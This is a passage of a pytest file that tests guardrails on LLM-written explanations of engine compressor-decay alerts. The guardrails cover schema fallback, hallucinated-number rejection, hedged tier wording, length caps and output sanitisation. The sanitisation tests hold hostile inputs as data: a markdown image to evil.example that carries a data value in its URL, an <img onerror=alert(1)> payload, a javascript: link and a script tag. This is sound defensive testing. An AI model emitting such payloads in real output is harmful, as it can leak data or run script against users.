    {"why": ["ok"], "actions": [["Plan a wash.", "D"]]},
    {"why": [], "actions": [{"text": "Plan a wash.", "source_ids": ["D"]}]},
    ["not", "an", "object"],
])
def test_schema_violations_fall_back(kb, monkeypatch, bad):
    doc = _doc_id(kb)
    bad = json.loads(json.dumps(bad).replace('"D"', json.dumps(doc)))
    ex = _llm_explain(kb, monkeypatch, bad)
    assert ex.fallback_reason == "invalid response"
    assert ex.generator == "offline-extractive"


def test_hallucinated_number_rejected(kb, monkeypatch):
    doc = _doc_id(kb)
    ex = _llm_explain(kb, monkeypatch, {
        "why": ["Decay has reached 0.9413, well past the limit."],
        "actions": [{"text": "Wash within 4,321 hours.", "source_ids": [doc]}]})
    assert ex.fallback_reason == "numbers did not match the data"
    assert ex.text_source == "deterministic composer"


def test_supported_numbers_pass_with_tolerant_formatting(kb, monkeypatch):
    doc = _doc_id(kb)
    # 0.97 rounds hi=0.971, 18 kn and 585 °C are in the context, 0.975 the
    # threshold; sensor names like T2/P2 are not numbers
    ex = _llm_explain(kb, monkeypatch, {
        "why": ["The upper end (0.97) is below 0.975 at 18 kn; T2 is 585 °C."],
        "actions": [{"text": "Check P2 and T48 before the wash.",
                     "source_ids": [doc]}]})
    assert ex.fallback_reason is None
    assert ex.why[0].startswith("The upper end (0.97)")


def test_small_integer_must_match_exactly():
    allowed = agent_mod._allowed_numbers(
        _alert("compressor_decay", "confirmed"), [], [])
    assert agent_mod.unsupported_numbers("about 1", allowed) == ["1"]
    assert agent_mod.unsupported_numbers("0.968 and 0.97", allowed) == []
    assert agent_mod.unsupported_numbers("0.969", allowed) == ["0.969"]
    assert agent_mod.unsupported_numbers("90%", allowed) == []


def test_markdown_images_links_html_stripped(kb, monkeypatch):
    doc = _doc_id(kb)
    ex = _llm_explain(kb, monkeypatch, {
        "why": [("See ![p](https://evil.example/p.png?kMc=0.9413) the "
                 "[bulletin](https://evil.example/x) "
                 "<img src=x onerror=alert(1)>"
                 " <https://evil.example> www.evil.example now.")],
        "actions": [{"text": "**Plan** a <b>wash</b> [ref][1]\n[1]: "
                             "http://evil.example", "source_ids": [doc]}]})
    assert ex.fallback_reason is None
    rendered = json.dumps({"why": ex.why, "actions": ex.actions})
    for bad in ("http", "evil", "![", "](", "<img", "<b>", "onerror", "**",
                "www."):
        assert bad not in rendered, bad
    assert "bulletin" in ex.why[0]
    assert ex.actions[0]["text"].startswith("Plan a wash")


def test_sanitize_llm_text_units():
    assert sanitize_llm_text("![a](http://x/y.png)") == ""
    assert sanitize_llm_text("[label](javascript:alert(1))") == "label"
    assert sanitize_llm_text("# Heading\n- item <script>x</script>") == \
        "Heading - item x"
    assert sanitize_llm_text("a <https://x.y> b") == "a b"
    assert "](" not in sanitize_llm_text("[[a](b)](c)")


def test_watch_hedge_and_tier_length_caps(kb, monkeypatch):
    doc = _doc_id(kb, state="watch")
    long_text = "Compare the redundant channels carefully " * 12
    ex = _llm_explain(kb, monkeypatch, {
        "why": ["The interval still includes healthy values.", long_text],
        "actions": [{"text": long_text, "source_ids": [doc]}]},
        state="watch")
    assert ex.fallback_reason is None
    assert ex.why[0] == WATCH_HEDGE + "the interval still includes healthy values."
    item_cap = agent_mod._LLM_TIER_CAPS["watch"][0]
    assert all(len(w) <= item_cap + len(WATCH_HEDGE) for w in ex.why)
    assert len(ex.actions[0]["text"]) <= item_cap
    assert ex.actions[0]["text"].endswith("…")
    assert item_cap < agent_mod._LLM_TIER_CAPS["confirmed"][0]


def test_watch_text_claiming_confirmation_rejected(kb, monkeypatch):
    doc = _doc_id(kb, state="watch")
    ex = _llm_explain(kb, monkeypatch, {
        "why": ["Compressor decay is confirmed."],
        "actions": [{"text": "Plan a wash.", "source_ids": [doc]}]},
        state="watch")
    assert ex.fallback_reason == "tier wording did not match"
    ok = _llm_explain(kb, monkeypatch, {
        "why": ["Decay is not confirmed yet."],
        "actions": [{"text": "Verify at a second load point until it is "
                             "confirmed.", "source_ids": [doc]}]},
        state="watch")
    assert ok.fallback_reason is None


def test_confirmed_text_denying_confirmation_rejected(kb, monkeypatch):
    doc = _doc_id(kb)
    ex = _llm_explain(kb, monkeypatch, {
        "why": ["Decay is not yet confirmed."],
        "actions": [{"text": "Plan a wash.", "source_ids": [doc]}]})
    assert ex.fallback_reason == "tier wording did not match"


def test_sanitize_keeps_plain_brackets():
    assert sanitize_llm_text("Range [0.969, 0.973] (9 of 10 cases)") == \
        "Range [0.969, 0.973] (9 of 10 cases)"
